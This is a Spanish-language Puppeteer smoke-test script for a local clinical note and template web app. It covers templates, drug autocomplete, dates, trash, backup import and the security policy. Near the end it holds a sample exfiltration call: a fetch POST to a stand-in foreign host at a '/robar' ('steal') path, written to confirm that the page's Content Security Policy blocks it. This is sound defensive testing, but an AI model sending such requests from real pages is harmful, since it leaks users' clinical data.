// Pruebas "de humo": abren la app en Chrome sin ventana y comprueban que lo básico funciona.
//
//   npm test                                   → prueba ../Plantillas-clinicas.html
//   node pruebas/humo.mjs ruta.html            → prueba otro archivo
//   node pruebas/humo.mjs ruta.html --sin-datos → para la versión sin base clínica
//
// Chrome: se usa el de /Applications; otra ruta con la variable CHROME=/ruta/a/chrome.
import path from "node:path";
import { fileURLToPath, pathToFileURL } from "node:url";
import puppeteer from "puppeteer-core";

const raiz = path.dirname(path.dirname(fileURLToPath(import.meta.url)));
const archivo = path.resolve(process.argv.slice(2).find((a) => !a.startsWith("--")) || path.join(raiz, "..", "Plantillas-clinicas.html"));
const sinDatos = process.argv.includes("--sin-datos");
const chrome = process.env.CHROME || "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome";

const espera = (ms) => new Promise((r) => setTimeout(r, ms));
let fallos = 0;
const ok = (cond, texto, detalle = "") => {
  console.log(`${cond ? "  ✓" : "  ✗"} ${texto}${!cond && detalle ? ` → ${detalle}` : ""}`);
  if (!cond) fallos++;
};

const navegador = await puppeteer.launch({ executablePath: chrome, headless: "new" });
const pg = await navegador.newPage();
const errores = [];
pg.on("pageerror", (e) => errores.push(e.message));
// Bloqueos de la política de seguridad (CSP) en la página o en las calculadoras.
const bloqueosCSP = [];
pg.on("console", (m) => /Content Security Policy/i.test(m.text()) && bloqueosCSP.push(m.text().slice(0, 160)));
await pg.setViewport({ width: 1300, height: 900 });
await pg.goto(pathToFileURL(archivo).href);
await espera(2500);
const ev = (fn, ...a) => pg.evaluate(fn, ...a);
const clic = async (sel) => {
  await ev((s) => document.querySelector(s)?.click(), sel);
  await espera(400);
};

console.log(`Probando ${path.basename(archivo)}${sinDatos ? " (sin datos)" : ""}`);

// 1. Arranque
const titulo = await pg.title();
ok(/v\d+\.\d+\.\d+/.test(titulo), "La página arranca y el título lleva la versión", titulo);

// 2. Plantillas
console.log("Plantillas");
const nPlantillas = await ev(() => document.querySelectorAll('#sidebody [data-a="open"]').length);
if (sinDatos) {
  const titulos = await ev(() => [...document.querySelectorAll('#sidebody [data-a="open"]')].map((e) => e.textContent));
  ok(!titulos.some((t) => /INBIO|SWITCH|Cemidon/i.test(t)), "No incluye tu base clínica (solo los 3 ejemplos genéricos)", titulos.join(", "));
}
else {
  ok(nPlantillas > 5, "La lista de plantillas tiene contenido", `${nPlantillas}`);
  ok(await ev(() => !!document.querySelector("#sidebody details.qv-cg[style]")), "Los grupos con color tienen fondo");
  const id = await ev(() => {
    for (const e of document.querySelectorAll('#sidebody [data-a="open"]')) if (/INBIO2\/SW$/.test(e.textContent)) return e.dataset.id;
  });
  ok(!!id, "Existe la plantilla INBIO2/SW");
  if (id) {
    await clic(`#sidebody [data-a="open"][data-id="${id}"]`);
    ok(await ev(() => !document.querySelector(".med-dyn-bar")), "Sin panel grande de fármacos");
    ok(await ev(() => !!document.getElementById("med-hint")), "Aparece la línea de ayuda de huecos");
    ok(await ev(() => document.querySelectorAll("#tpl-rt-preview .med-slot-ph").length === 2), "Se ven los 2 huecos de fármaco 💉");
    ok(await ev(() => !document.querySelector('[data-a="medpostog"]')), "No aparece la casilla de posología");
    const centro = (sel) => ev((s) => { const b = document.querySelector(s).getBoundingClientRect(); return { x: b.left + b.width / 2, y: b.top + b.height / 2 }; }, sel);
    let c = await centro("#tpl-rt-preview .med-slot-ph");
    await pg.mouse.click(c.x, c.y);
    await espera(200);
    ok(await ev(() => { const m = document.getElementById("qvmp"); return !!m && !m.hidden && document.activeElement?.classList.contains("qvm-in"); }), "Clic en 💉 abre la lista con buscador");
    await pg.keyboard.type("ada");
    await pg.keyboard.press("Enter");
    await espera(250);
    ok(await ev(() => /ADALIMUMAB/.test(document.querySelector("#tpl-rt-preview .med-inj")?.textContent || "")), "Elegir un fármaco rellena el hueco");
    ok(await ev(() => document.querySelectorAll("#tpl-rt-preview .med-slot-ph").length === 1), "Queda libre solo el 2.º hueco");
    c = await centro("#tpl-rt-preview .med-inj");
    await pg.mouse.click(c.x, c.y);
    await espera(200);
    c = await centro('#qvmp [data-qvm="quitar"]');
    await pg.mouse.click(c.x, c.y);
    await espera(250);
    ok(await ev(() => document.querySelectorAll("#tpl-rt-preview .med-slot-ph").length === 2), "Clic en un fármaco puesto permite quitarlo");
    // Fechas con calendario
    const fecha0 = await ev(() => document.querySelector("#tpl-rt-preview .fecha-ph")?.textContent || "");
    ok(/^\d{1,2}\/\d{1,2}\/\d{4}$/.test(fecha0), "Las fechas de la plantilla aparecen pulsables", fecha0);
    if (fecha0) {
      c = await centro("#tpl-rt-preview .fecha-ph");
      await pg.mouse.click(c.x, c.y);
      await espera(200);
      ok(await ev(() => { const k = document.getElementById("qvcal"); return !!k && !k.hidden && k.querySelectorAll(".cal-d").length >= 28; }), "Clic en una fecha abre el calendario");
      c = await centro('#qvcal [data-cal="salto"][data-n="2"]');
      await pg.mouse.click(c.x, c.y);
      await espera(250);
      const [d, m, a] = fecha0.split("/").map(Number);
      const f = new Date(a, m - 1, d + 14);
      const esperada = `${String(f.getDate()).padStart(2, "0")}/${String(f.getMonth() + 1).padStart(2, "0")}/${f.getFullYear()}`;
      ok(await ev((e) => document.querySelector("#tpl-rt-preview .fecha-ph.cambiada")?.textContent === e, esperada), "«+2 sem» cambia la fecha a dos semanas después", esperada);
      c = await centro("#tpl-rt-preview .fecha-ph.cambiada");
      await pg.mouse.click(c.x, c.y);
      await espera(200);
      c = await centro('#qvcal .cal-d[data-d="1"]:not(.fuera)');
      await pg.mouse.click(c.x, c.y);
      await espera(250);
      ok(await ev(() => /^0?1\//.test(document.querySelector("#tpl-rt-preview .fecha-ph.cambiada")?.textContent || "")), "Se puede elegir cualquier día en el calendario");
      await clic('[data-a="use"]');
      ok(await ev(() => /(^|\D)0?1\/\d{2}\/\d{4}/.test(document.getElementById("x")?.textContent || "")), "«Usar en Redactar» lleva la fecha cambiada");
      await clic('[data-a="sec"][data-c="tpl"]');
      await clic(`#sidebody [data-a="open"][data-id="${id}"]`);
      ok(await ev((o) => document.querySelector("#tpl-rt-preview .fecha-ph")?.textContent === o && !document.querySelector(".fecha-ph.cambiada"), fecha0), "Al volver a abrir la plantilla, la fecha es la original");
    }
    // Atrás/Adelante del navegador: cada plantilla conserva solo sus propias fechas
    const idB = await ev(() => { for (const e of document.querySelectorAll('#sidebody [data-a="open"]')) if (/^INBIO2\/SWO$/.test(e.textContent)) return e.dataset.id; });
    if (idB && fecha0) {
      await clic(`#sidebody [data-a="open"][data-id="${idB}"]`);
      const fechaB = await ev(() => document.querySelector("#tpl-rt-preview .fecha-ph")?.textContent);
      await clic(`#sidebody [data-a="open"][data-id="${id}"]`);
      c = await centro("#tpl-rt-preview .fecha-ph");
      await pg.mouse.click(c.x, c.y);
      await espera(200);
      c = await centro('#qvcal [data-cal="salto"][data-n="4"]');
      await pg.mouse.click(c.x, c.y);
      await espera(250);
      await pg.goBack();
      await espera(600);
      ok(await ev((f) => document.querySelector("#tpl-rt-preview .fecha-ph")?.textContent === f && !document.querySelector(".fecha-ph.cambiada"), fechaB), "Atrás en el navegador: la otra plantilla no hereda la fecha cambiada", fechaB);
      await pg.goForward();
      await espera(600);
      ok(await ev(() => !!document.querySelector("#tpl-rt-preview .fecha-ph.cambiada")), "Adelante: la plantilla conserva su propia fecha cambiada");
    }
  }
}

// 2b. Organizador común: colores, renombrar y eliminar categoría (Plantillas y Notas)
const probarOrganizador = async (seccion, acc) => {
  await clic(`[data-a="${acc.org}"]`);
  ok(await ev((a) => !!document.querySelector(`#sidebody [data-a="${a}"]`), acc.ren), `${seccion}: «Organizar» muestra los botones de categoría`);
  const ruta = await ev((a) => document.querySelector(`#sidebody [data-a="${a}"]`).dataset.c, acc.ren);
  // color
  await clic(`#sidebody [data-a="${acc.col}"][data-c="${ruta}"]`);
  await ev(() => { const v = document.getElementById("ccp"); v.value = "#12a150"; v.dispatchEvent(new Event("change")); });
  await pg.keyboard.press("Escape"); // cerrar la paleta de color del sistema, como haría una persona
  await espera(300);
  ok(await ev((r) => (document.querySelector(`#sidebody summary[data-dp="${CSS.escape(r)}"]`)?.getAttribute("style") || "").includes("#12a150"), ruta), `${seccion}: cambiar el color de una categoría`);
  // renombrar
  await clic(`#sidebody [data-a="${acc.ren}"][data-c="${ruta}"]`);
  await ev(() => { document.getElementById("rn").value = "Grupo renombrado"; });
  await clic(`[data-a="${acc.guardar}"]`);
  const tras = await ev(() => [...document.querySelectorAll("#sidebody summary[data-dp]")].map((e) => e.dataset.dp));
  ok(tras.includes("Grupo renombrado") && !tras.includes(ruta), `${seccion}: renombrar una categoría`, tras.join(", "));
  ok(await ev(() => (document.querySelector('#sidebody summary[data-dp="Grupo renombrado"]')?.getAttribute("style") || "").includes("#12a150")), `${seccion}: el color sigue a la categoría renombrada`);
  // pantalla de eliminar (sin confirmar)
  await clic(`#sidebody [data-a="${acc.del}"][data-c="Grupo renombrado"]`);
  ok(await ev((u) => new RegExp(`tiene \\d+ ${u}`).test(document.getElementById("app").textContent), acc.unidad), `${seccion}: la pantalla de eliminar cuenta lo que contiene`);
  await clic(`[data-a="${acc.volver}"]`);
  // deshacer el renombrado (y el color)
  await clic('[data-a="undo"]');
  await clic('[data-a="undo"]');
  const final = await ev(() => [...document.querySelectorAll("#sidebody summary[data-dp]")].map((e) => e.dataset.dp));
  ok(final.includes(ruta), `${seccion}: deshacer recupera la categoría original`, final.join(", "));
  await clic(`[data-a="${acc.org}"]`);
};
if (!sinDatos) {
  await clic('[data-a="sec"][data-c="tpl"]');
  await probarOrganizador("Plantillas", { org: "org", ren: "catren", col: "catcol", del: "catdel", guardar: "rensave", volver: "back", unidad: "plantilla" });
  await clic('[data-a="sec"][data-c="notes"]');
  await probarOrganizador("Notas", { org: "norg", ren: "ncatren", col: "ncatcol", del: "ncatdel", guardar: "nrensave", volver: "nback", unidad: "nota" });
}

// 2c. Papelera de plantillas
if (!sinDatos) {
  console.log("Papelera de plantillas");
  await clic('[data-a="sec"][data-c="tpl"]');
  const antes = await ev(() => document.querySelectorAll('#sidebody [data-a="open"]').length);
  const victima = await ev(() => { const b = document.querySelector('#sidebody details [data-a="open"]'); return { id: b.dataset.id, titulo: b.textContent }; });
  await clic(`#sidebody [data-a="open"][data-id="${victima.id}"]`);
  await clic('[data-a="del"]');
  ok(await ev(() => document.querySelectorAll('#sidebody [data-a="open"]').length) === antes - 1, "Eliminar quita la plantilla de la lista");
  ok(await ev(() => /Papelera \(1\)/.test(document.querySelector('[data-a="tpap"]')?.textContent || "")), "Aparece «🗑 Papelera (1)»");
  await clic('[data-a="tpap"]');
  ok(await ev((t) => [...document.querySelectorAll('#sidebody [data-a="tpapver"]')].some((b) => b.textContent === t), victima.titulo), "La plantilla está en la papelera");
  await clic(`#sidebody [data-a="tpapver"][data-id="${victima.id}"]`);
  ok(await ev(() => /Esta plantilla está en la papelera/.test(document.getElementById("app").textContent)), "Se puede abrir y ver en la papelera");
  await clic('#app [data-a="tpaprest"]');
  ok(await ev(() => document.querySelectorAll('#sidebody [data-a="open"]').length) === antes, "Restaurar la devuelve a la lista");
  ok(await ev(() => !document.querySelector('[data-a="tpap"]')), "Con la papelera vacía desaparece el botón");
  // eliminar definitivamente
  await clic(`#sidebody [data-a="open"][data-id="${victima.id}"]`);
  await clic('[data-a="del"]');
  pg.once("dialog", (d) => d.accept());
  await clic('[data-a="tpap"]');
  await clic(`#sidebody [data-a="tpapver"][data-id="${victima.id}"]`);
  await clic('#app [data-a="tpapkill"]');
  ok(await ev((n) => document.querySelectorAll('#sidebody [data-a="open"]').length === n && !document.querySelector('[data-a="tpap"]'), antes - 1), "Eliminar definitivamente la borra de la papelera");
  await clic('[data-a="undo"]'); // red de seguridad: Deshacer la recupera mientras la pestaña siga abierta
  ok(await ev(() => document.querySelectorAll('#sidebody [data-a="open"]').length) === antes, "Deshacer recupera la plantilla eliminada");
}

// 2d. Seguridad de datos: fallo al guardar e importación de copias
if (!sinDatos) {
  console.log("Seguridad de datos");
  // Simula un disco lleno: el guardado en la base de datos del navegador se cancela.
  await ev(() => {
    const original = IDBObjectStore.prototype.put;
    window.__putOriginal = original;
    IDBObjectStore.prototype.put = function (...a) {
      const r = original.apply(this, a);
      if (a[1] === "plantillas_notes") this.transaction.abort();
      return r;
    };
  });
  if (!(await ev(() => !!document.querySelector('#sidebody [data-a="nnew"]')))) await clic('[data-a="sec"][data-c="notes"]');
  await clic('[data-a="nnew"]');
  await pg.focus("#nt");
  await pg.keyboard.type("Nota que no se puede guardar");
  await espera(1200);
  ok(await ev(() => /No se pudo guardar/.test(document.getElementById("toast")?.textContent || "")), "Si falla el guardado de una nota, se avisa");
  await ev(() => { IDBObjectStore.prototype.put = window.__putOriginal; });
  // Una copia que intenta activar un corrector en red no lo consigue
  await clic('[data-a="sec"][data-c="cfg"]');
  const copia = JSON.stringify({ app: "plantillas-clinicas", plantillas: [{ id: "copiaprueba", title: "Copia de prueba", text: "Hola" }], corrector_config: { mode: "custom", url: "https://servidor-ajeno.example/v2", lang: "es" } });
  const importado = await ev((c) => { const t = document.getElementById("bk"); if (!t) return false; t.value = c; document.querySelector('[data-a="imp"]')?.click(); return true; }, copia);
  await espera(2000);
  ok(importado, "Se puede importar una copia desde Configuración");
  ok(await ev(() => /corrector en red/.test(document.getElementById("toast")?.textContent || "")), "Avisa de que la copia pedía un corrector en red");
  await clic('[data-a="sec"][data-c="comp"]');
  ok(await ev(() => /100% Local/.test(document.getElementById("app").textContent) && !/LanguageTool/.test(document.getElementById("app").textContent)), "El corrector sigue siendo local tras importar");
  // Importar una plantilla que está en la papelera: no se duplica
  await clic('[data-a="sec"][data-c="tpl"]');
  const enPap = await ev(() => { const b = document.querySelector('#sidebody details [data-a="open"]'); return { id: b.dataset.id, titulo: b.textContent }; });
  await clic(`#sidebody [data-a="open"][data-id="${enPap.id}"]`);
  await clic('[data-a="del"]');
  await clic('[data-a="sec"][data-c="cfg"]');
  await ev((c) => { const t = document.getElementById("bk"); t.value = c; document.querySelector('[data-a="imp"]')?.click(); }, JSON.stringify({ app: "plantillas-clinicas", plantillas: [{ id: enPap.id, title: enPap.titulo, text: "Importada" }] }));
  await espera(800);
  await clic('[data-a="sec"][data-c="tpl"]');
  ok(await ev((id) => document.querySelectorAll(`#sidebody [data-a="open"][data-id="${id}"]`).length === 1 && !document.querySelector('[data-a="tpap"]'), enPap.id), "Importar una plantilla que estaba en la papelera la saca de la papelera");
}

// 3. Notas: autocompletado de fármacos
console.log("Notas");
// (volver a pulsar la sección en la que ya estás pliega la barra lateral)
if (!(await ev(() => !!document.querySelector('#sidebody [data-a="nnew"]')))) await clic('[data-a="sec"][data-c="notes"]');
await clic('[data-a="nnew"]');
ok(await ev(() => !document.querySelector("#app .med-dyn-bar")), "No hay panel grande de fármacos encima de la nota");
await pg.focus("#x");
await pg.keyboard.type("Fármaco: ada");
await espera(150);
const abierto = await ev(() => { const m = document.getElementById("qvmp"); return !!m && !m.hidden && m.querySelectorAll(".qvm-i").length > 0; });
ok(abierto, "Al escribir «Fármaco:» aparece la lista de fármacos");
await pg.keyboard.press("Enter");
await espera(200);
const nota = await ev(() => document.getElementById("x").innerHTML);
ok(/<b>ADALIMUMAB[^<]*<\/b>/.test(nota), "Intro inserta el fármaco en negrita", nota.slice(0, 120));
ok(!/mg\/2 sem/.test(nota), "Sin dosis añadida por la app");
ok(!/style=/.test(nota), "Sin estilos sobrantes en el texto");

// 4. Redactar
console.log("Redactar");
await clic('[data-a="sec"][data-c="comp"]');
ok(await ev(() => !!document.querySelector("#x[contenteditable=true]")), "El editor de Redactar está disponible");
await pg.focus("#x");
await pg.keyboard.type("El pacinte refiere dolor de barriga desde ayer. ");
await espera(2500);
const resumen = await ev(() => (document.getElementById("ltsum")?.textContent || "").trim());
ok(/\d/.test(resumen), "El corrector revisa el texto y muestra un resumen", resumen.slice(0, 120));
ok(await ev(() => !document.querySelector(".med-dyn-bar")), "Redactar tampoco tiene el panel grande");
await pg.keyboard.type("Fármaco: tofa");
await espera(150);
await pg.keyboard.press("Enter");
await espera(200);
ok(await ev(() => /<b>TOFACITINIB[^<]*<\/b>/.test(document.getElementById("x").innerHTML)), "En Redactar, «Fármaco:» + Intro inserta el fármaco");
await clic('[data-a="medabrir"]');
ok(await ev(() => { const m = document.getElementById("qvmp"); return !!m && !m.hidden; }), "El botón «💉 Fármaco» abre la lista");
await pg.keyboard.press("Escape");

// 5. Calculadoras
console.log("Calculadoras");
await clic('[data-a="sec"][data-c="calc"]');
ok(await ev(() => document.querySelectorAll("#sidebody .rw").length > 0), "Hay calculadoras en la lista");
await espera(1500);
const marco = pg.frames().find((f) => f !== pg.mainFrame());
const textoCalc = marco ? await marco.evaluate(() => document.body?.innerText || "").catch(() => "") : "";
ok(/PHQ-9/.test(textoCalc) && textoCalc.length > 500, "La calculadora carga y se muestra dentro de su marco", `${textoCalc.length} caracteres`);
const pdf = marco
  ? await marco
      .evaluate(() => {
        const doc = new window.jspdf.jsPDF();
        doc.text("Prueba", 10, 10);
        return doc.output("blob").size;
      })
      .catch((e) => String(e))
  : 0;
ok(typeof pdf === "number" && pdf > 1000, "La calculadora puede generar PDF", String(pdf));

// 6. Configuración
console.log("Configuración");
await clic('[data-a="sec"][data-c="cfg"]');
const meds = await ev(() => (document.getElementById("medlist")?.value || "").split("\n").filter(Boolean).length);
ok(meds > 10, "La lista de medicamentos se carga", `${meds}`);
const verTitulo = /v(\d+\.\d+\.\d+)/.exec(titulo)?.[1];
ok(await ev((v) => document.body.textContent.includes(v), verTitulo), "El historial muestra la versión actual");

// 7. Catalán
console.log("Idioma");
await clic('[data-a="uilang"][data-c="ca"]');
ok(await ev(() => /Configuració|Plantilles/.test(document.body.textContent)), "La interfaz cambia a catalán");
await clic('[data-a="sec"][data-c="comp"]');
ok(await ev(() => /Enganxa o carrega una plantilla/.test(document.getElementById("app").textContent)), "Redactar: la explicación está en catalán");
await clic('[data-a="sec"][data-c="cfg"]');
await espera(800);
ok(await ev(() => /castellà/.test(document.getElementById("qvdicst")?.textContent || "") && /Llista de medicaments/.test(document.getElementById("medlist")?.getAttribute("aria-label") || "")), "Configuración: estado de diccionarios y etiquetas en catalán");
await clic('[data-a="uilang"][data-c="es"]');

ok(await ev(() => !!document.querySelector('meta[http-equiv="Content-Security-Policy"]')), "La página tiene política de seguridad (CSP)");
ok(bloqueosCSP.length === 0, "La política de seguridad no bloquea nada de la app", bloqueosCSP.join(" | "));
ok(
  await ev(async () => {
    let bloqueado = false;
    const vigia = (e) => /servidor-ajeno/.test(e.blockedURI) && (bloqueado = true);
    document.addEventListener("securitypolicyviolation", vigia);
    try {
      await fetch("https://servidor-ajeno.example/robar", { method: "POST", body: "x" });
    } catch {}
    await new Promise((r) => setTimeout(r, 100));
    document.removeEventListener("securitypolicyviolation", vigia);
    return bloqueado;
  }),
  "La política de seguridad impide enviar datos a un servidor ajeno",
);
bloqueosCSP.splice(0); // el bloqueo anterior es intencionado
ok(errores.length === 0, "Sin errores de JavaScript", errores.join(" | "));
await navegador.close();
console.log(fallos ? `\n✗ ${fallos} prueba(s) fallida(s)` : "\n✓ Todo correcto");
process.exit(fallos ? 1 : 0);
